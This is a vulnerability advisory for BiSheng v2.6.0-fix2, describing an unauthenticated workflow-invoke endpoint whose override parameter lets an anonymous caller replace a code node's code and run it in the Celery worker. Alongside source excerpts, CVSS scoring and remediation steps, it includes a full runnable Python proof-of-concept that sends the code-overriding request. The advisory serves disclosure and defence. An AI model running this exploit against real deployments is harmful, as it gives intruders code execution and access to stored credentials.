# BiSheng v2.6.0-fix2 unauthenticated workflow override leads to worker RCE (CWE-306, CVSS 8.1)

## Summary

BiSheng through v2.6.0-fix2 exposes an unauthenticated OpenAPI endpoint, POST /api/v2/workflow/invoke, that accepts a caller-supplied override object and applies it to workflow node parameters. The endpoint resolves any WORKFLOW-type flow UUID in the default operator's tenant without an ownership check and executes the flow as the server-configured default operator (user 1, the initial administrator). An anonymous attacker who knows a flow UUID can override a code node's code parameter, which the Celery worker compiles and executes, resulting in arbitrary code execution; disabling enable_guest_access does not block this endpoint.

## Details

Affected product: BiSheng (dataelement/bisheng)
Affected version: through v2.6.0-fix2 (verified on v2.6.0-fix2, the latest 2.6.x GitHub Release, commit 09b9b4d8, released 2026-08-11)
Component: OpenAPI v2 workflow endpoint / Celery workflow worker
CWE: CWE-306 (primary), CWE-94

ROOT CAUSE

The v2 invoke endpoint has no authentication dependency and resolves the flow from the caller-supplied UUID:

    src/backend/bisheng/open_endpoints/api/endpoints/workflow.py:31-40
      @router.post('/invoke')
      async def invoke_workflow(request: Request,
                                workflow_id: UUID = Body(..., description='Workflow UniqueID'),
                                override: Optional[dict] = Body(default=None, description='override node params'),
                                stream: Optional[bool] = Body(default=True, description='Whether to stream calls'),
                                user_input: Optional[dict] = Body(default=None, description='User input', alias='input'),
                                message_id: Optional[int] = Body(default=None,
                                                                 description='MessageID,Once,Unique identifier of user input message'),
                                ...):

    src/backend/bisheng/open_endpoints/api/endpoints/workflow.py:41-48
      login_user = get_default_operator()
      workflow_id = workflow_id.hex
      # Query workflow information
      workflow_info = await FlowDao.aget_flow_by_id(workflow_id)
      if not workflow_info:
          raise NotFoundError.http_exception()
      if workflow_info.flow_type != FlowType.WORKFLOW.value:
          raise NotFoundError.http_exception()

The flow lookup checks only that the flow exists and has type WORKFLOW; it does not check ownership, share grants, or whether the flow is published. The query is scoped to the default operator's tenant, so the issue is exploitable within that tenant. The endpoint then applies the caller-supplied override:

    src/backend/bisheng/open_endpoints/api/endpoints/workflow.py:67-71
      workflow.set_workflow_data(workflow_info.data, override=override)
      workflow.set_workflow_status(WorkflowStatus.WAITING.value)
      # Start asynchronous task
      execute_workflow.apply_async([unique_id, workflow_id, chat_id, login_user.user_id, "api"],
                                   queue=execute_worker)

The override is applied with no node-type or parameter-key allowlist:

    src/backend/bisheng/worker/workflow/redis_callback.py:68-82
      def set_workflow_data(self, data: Dict, override: Dict = None):
          data = self.override_nodes_params(data, override)
          self.redis_client.set(self.workflow_data_key, data, expiration=self.workflow_expire_time)

      @staticmethod
      def override_nodes_params(data: Dict, override: Dict = None) -> Dict:
          if not override:
              return data

          def replace_param(one_params: List[Dict], one_node_id: str):
              for param in one_params:
                  param_key = param.get('key')
                  if param_key not in override[one_node_id]:
                      continue
                  param['value'] = override[one_node_id][param_key]

The code node compiles and executes the resulting code in the Celery worker:

    src/backend/bisheng/workflow/nodes/code/code_parse.py:91-92
      compiled_func = compile(ast.Module(body=[node], type_ignores=[]), "<string>", "exec")
      exec(compiled_func, self.exec_globals, self.exec_locals)

    src/backend/bisheng/workflow/nodes/code/code.py:31-34
      def _run(self, unique_id: str):
          main_params = self._parse_code_input()

          main_ret = self._code_parser.exec_method('main', **main_params)

The endpoint does not read the enable_guest_access setting. The setting is read in only three places in the backend: flow.py:21, assistant.py:267, and assistant.py:287:

    src/backend/bisheng/open_endpoints/api/endpoints/flow.py:20-22
      # Determine if the configuration under is turned on
      if not settings.get_from_db("default_operator").get("enable_guest_access"):
          raise HTTPException(status_code=403, detail="No permission to access")

A grep of workflow.py finds no reference to settings or enable_guest_access. The shipped default_operator configuration sets user: 1 and enable_guest_access: true (src/backend/bisheng/initdb_config.yaml:35-38); get_default_operator() loads that user from the database (src/backend/bisheng/open_endpoints/domain/utils.py:36-50).

WHY THIS IS A VULNERABILITY

- "The flow UUID is a capability token." A UUID is not a credential: it appears in share links (the client route /chat/flow/:flowId carries it), frontend resources, logs, and exported flow definitions. The endpoint never verifies that the caller is the owner or a grantee of the flow; the UUID is the only value needed to address it.
- "The override is only for temporary parameter changes." The override has no allowlist. It replaces any param whose key matches, including the code node's code, code_input, and code_output parameters. The code node then compiles and executes the supplied code in the worker.
- "enable_guest_access disables anonymous access." The setting is checked only in flow.py:21, assistant.py:267, and assistant.py:287. The invoke endpoint is registered without the check, so it remains reachable when guest access is disabled. This was verified dynamically: with enable_guest_access=false, GET /api/v2/flows/{id} returned a business status_code 403 in an HTTP 200 envelope while the anonymous invoke still returned 200 and executed the marker.
- "The default operator is a trusted internal identity." The caller is anonymous; the server substitutes the configured default operator (user 1 in the shipped configuration) and executes the flow under that identity. The caller never authenticates as that user.
- "A code node is required; not every workflow has one." The code node is a standard built-in node type (NodeType.CODE, src/backend/bisheng/workflow/common/node.py:14), and the stock workflow template defines its editable code_input, code, and code_output parameters (src/frontend/platform/src/controllers/API/workflow.ts:173, 975-1021). The attacker needs one such flow in the target tenant. The precondition narrows the affected set but does not mitigate the flaw: the unauthenticated caller is not the flow owner. The same override also works on non-code nodes; the 2026-11-19 verification anonymously overrode a start node's guide_word, so flows without a code node still expose unauthorized parameter modification, while any flow with one exposes code execution.

## Proof of Concept

Preconditions:
  - A known WORKFLOW-type flow UUID that contains a code node. Such UUIDs appear in share links (/chat/flow/:flowId), frontend resources, logs, and exported flow definitions.
  - The code node id. When guest access is enabled (the shipped default; src/backend/bisheng/initdb_config.yaml:38), the flow definition is available anonymously at GET /api/v2/flows/{workflow_id}; otherwise take the node id from the share page or logs. The invoke endpoint itself does not check guest access.
  - For marker verification, access to the worker container.

Setup:
    export BISHENG_BASE=http://127.0.0.1:7860
    export WORKFLOW_ID='<a WORKFLOW-type flow UUID>'
    # optional; the script resolves it from the flow definition when omitted
    export CODE_NODE_ID='<code node id>'
    (Windows: use set VAR=value in cmd or $env:VAR="value" in PowerShell; BISHENG_BASE defaults to http://127.0.0.1:7860.)

Save the following as poc_bisheng_v2_invoke_override.py, then run:
    python3 poc_bisheng_v2_invoke_override.py

Script:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 unauthenticated workflow override leads to worker RCE (CWE-306, CVSS 8.1)
# Dynamically verified 2026-11-19 against BiSheng v2.6.0-fix2.

import json
import os
import secrets
import sys
import time
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
WORKFLOW_ID = os.environ.get("WORKFLOW_ID", "")
CODE_NODE_ID = os.environ.get("CODE_NODE_ID", "")

if not WORKFLOW_ID:
    sys.exit("Set WORKFLOW_ID to a known WORKFLOW-type flow UUID.")

def request(method, path, body=None):
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(BASE + path, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=240) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")
    except urllib.error.URLError as exc:
        return -1, repr(exc)

def api(body):
    try:
        parsed = json.loads(body)
    except Exception:
        return None, None, body[:300]
    return parsed.get("status_code"), parsed.get("data"), body[:300]

tag = secrets.token_hex(4)
marker = "BISHENG_MARKER_" + tag
marker_path = "/tmp/" + marker + ".txt"

if not CODE_NODE_ID:
    status, body = request("GET", "/api/v2/flows/" + WORKFLOW_ID)
    code, data, snippet = api(body)
    if code == 403:
        sys.exit("The flow definition endpoint is disabled (guest access off). "
                 "Set CODE_NODE_ID from the share page or logs.")
    flow_obj = data or {}
    flow_data = flow_obj.get("data") or {}
    if isinstance(flow_data, str):
        flow_data = json.loads(flow_data)
    for node in flow_data.get("nodes") or []:
        node_data = node.get("data") or {}
        if node_data.get("type") == "code":
            CODE_NODE_ID = node_data.get("id")
            break
    if not CODE_NODE_ID:
        sys.exit("No code node found in the flow definition; set CODE_NODE_ID.")

print("[*] workflow:", WORKFLOW_ID, "code node:", CODE_NODE_ID)

#Negative control: a non-existent workflow must fail.
status, body = request("POST", "/api/v2/workflow/invoke",
                       {"workflow_id": "0" * 32, "stream": False})
code, data, snippet = api(body)
print("[*] negative control (non-existent flow): HTTP", status, "status_code", code)

#Baseline: no override, the flow's original code runs.
status, body = request("POST", "/api/v2/workflow/invoke",
                       {"workflow_id": WORKFLOW_ID, "stream": False})
code, data, snippet = api(body)
print("[*] baseline (no override): HTTP", status, "status_code", code)
print("[*] baseline response:", snippet)

#Exploit: override the code node's code and its input/output contract.
exploit = "import os\ndef main():\n    os.system(%s)\n    return {'out': 'ok'}\n" % json.dumps(
    "printf %%s '%s' > %s" % (marker, marker_path))
override = {
    CODE_NODE_ID: {
        "code": exploit,
        "code_input": [],
        "code_output": [{"key": "out", "type": "string", "value": ""}],
    }
}
status, body = request("POST", "/api/v2/workflow/invoke",
                       {"workflow_id": WORKFLOW_ID, "stream": False, "override": override})
code, data, snippet = api(body)
print("[*] exploit: HTTP", status, "status_code", code)
print("[*] exploit response:", snippet)
time.sleep(2)

print("[*] Verify the marker inside the worker container:")
print("    docker exec <worker-container> cat " + marker_path)
print("[*] Cleanup:")
print("    docker exec <worker-container> rm -f " + marker_path)
```

Expected result:
  - The negative control returns HTTP 200 with a JSON body whose status_code is 404.
  - The baseline returns status_code 200 and does not create the marker for a flow that can run without external model configuration; a flow requiring user input or model access may return a non-200 baseline.
  - The exploit returns status_code 200 and creates the marker in the worker container with byte-exact content.
  - The exploit request carries no Cookie and no Authorization header.
  - The verification on v2.6.0-fix2 (2026-11-19) comprised 5/5 integration assertions and 7 adversarial checks, including the guest-access bypass (with enable_guest_access=false, the flow endpoint returned a business status_code 403 in an HTTP 200 envelope while the anonymous invoke still returned 200 and executed the marker). The script above reproduces the negative control, the baseline, and the exploit; the marker check is operator-side.

**Side effects / cleanup.** The invoke calls write Redis workflow state (`workflow:<unique_id>:data`, `:status`, `:event`, `:input`) and may create chat/audit rows through the Celery worker. Run this only on a disposable instance; delete the workflow keys and any created rows after the run.

## Impact

Vulnerability class: missing authentication for a critical function (CWE-306), leading to code injection (CWE-94) through the workflow override surface.

Who is affected: deployments that expose the /api/v2 OpenAPI surface and have at least one WORKFLOW-type flow with a code node. The attacker must know the flow UUID in the default operator's tenant; such UUIDs are present in share links, frontend resources, logs, and exported definitions. The flow does not need to be shared with the attacker, and the endpoint does not check ownership; the lookup is scoped to the default operator's tenant. Flows without a code node still expose unauthorized parameter modification through the same override, while any flow with a code node exposes code execution.

Attacker capabilities:
  - Execute arbitrary Python in the Celery workflow worker, with the privileges of the worker process. In the verified deployment the backend container runs as root (observed in companion probes in the same deployment); the worker uses the same image and has no user: override, so it also runs as root.
  - Read configuration and credentials reachable by the worker process, including the database, Redis, and MinIO connection settings.
  - Modify the flow's runtime data and output, and run any code node of the targeted flow.
  - Bypass the enable_guest_access policy: the invoke endpoint remains reachable when guest access is disabled.
  - No account, API key, or prior authentication is required.

CVSS 3.1: 8.1 (High) - CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H
  AV:N  the HTTP endpoint is reachable over the network
  AC:H  the attacker must obtain a valid WORKFLOW-type flow UUID; Flow.id is uuid4().hex and the v2 API exposes no anonymous list or enumeration endpoint, so the UUID must come from a share link, logs, frontend resource, or exported definition
  PR:N  no credentials are required
  UI:N  no other user interaction is required
  S:U   the code executes in the worker, which is part of the same deployment security scope as the API
  C:H   read worker-reachable configuration, credentials, and workflow data
  I:H   execute arbitrary code and modify workflow output
  A:H   code execution can stop or damage the worker process

Alternative scoring:
  - If the flow UUID is considered public (for example, an openly shared link), AC:L gives CVSS 3.1 9.8 (Critical) (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H).
  - If the worker is treated as a separate security scope from the API, S:C gives CVSS 3.1 10.0 (Critical) (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H); the combination AC:H/S:C is 9.0 (Critical).

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `through 2.6.0-fix2` (`<= 2.6.0-fix2`; verified on `2.6.0-fix2`, commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None identified within the tested 2.6.x scope; v3.0.x was not tested for this issue. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

The 2.6.x line receives critical fixes only; this report is provided for the maintainers' assessment and does not assert a backport obligation.

## Severity

| Field | Value |
|------|------|
| **Severity** | `High` |
| **Vector string** | `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| **Score** | `8.1` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 1-(1-0.56)(1-0.56)(1-0.56) = 0.914816; Impact (S:U) = 6.42 x 0.914816 = 5.873119; Exploitability = 8.22 x 0.85 x 0.44 x 0.85 x 0.85 = 2.221167; Base = roundup(5.873119 + 2.221167) = 8.1.

## Remediation

1. Require authentication and authorization on /api/v2/workflow/invoke (API key, signed request, or a real principal), and enforce the guest-access policy consistently on every v2 endpoint.
2. Remove the override surface, or restrict it to an explicit allowlist of non-code parameters; never allow code, tool, prompt, or credential parameters to be overridden by an unauthenticated caller.
3. Do not use the configured default operator as the identity for anonymous requests; bind each request to a real principal and enforce an ACL on the flow.
4. Sandbox the Code node (container or WASM) and restrict builtins, imports, filesystem, and network access.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-306 | Missing Authentication for Critical Function | Primary weakness: the root cause described in Details. |
| 2 | CWE-94 | Improper Control of Generation of Code | Secondary classification supported by the same chain. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-19 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-23 | Reported privately to the vendor (GitHub Security Advisory GHSA-vf27-7qhm-3gh9) |
| 2026-12-08 | This advisory published (vendor's 10-business-day response window expired 2026-12-07 with no response) |
| 2026-12-10 | Reported to the vendor (public GitHub issue [#2941](https://github.com/dataelement/bisheng/issues/2941)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
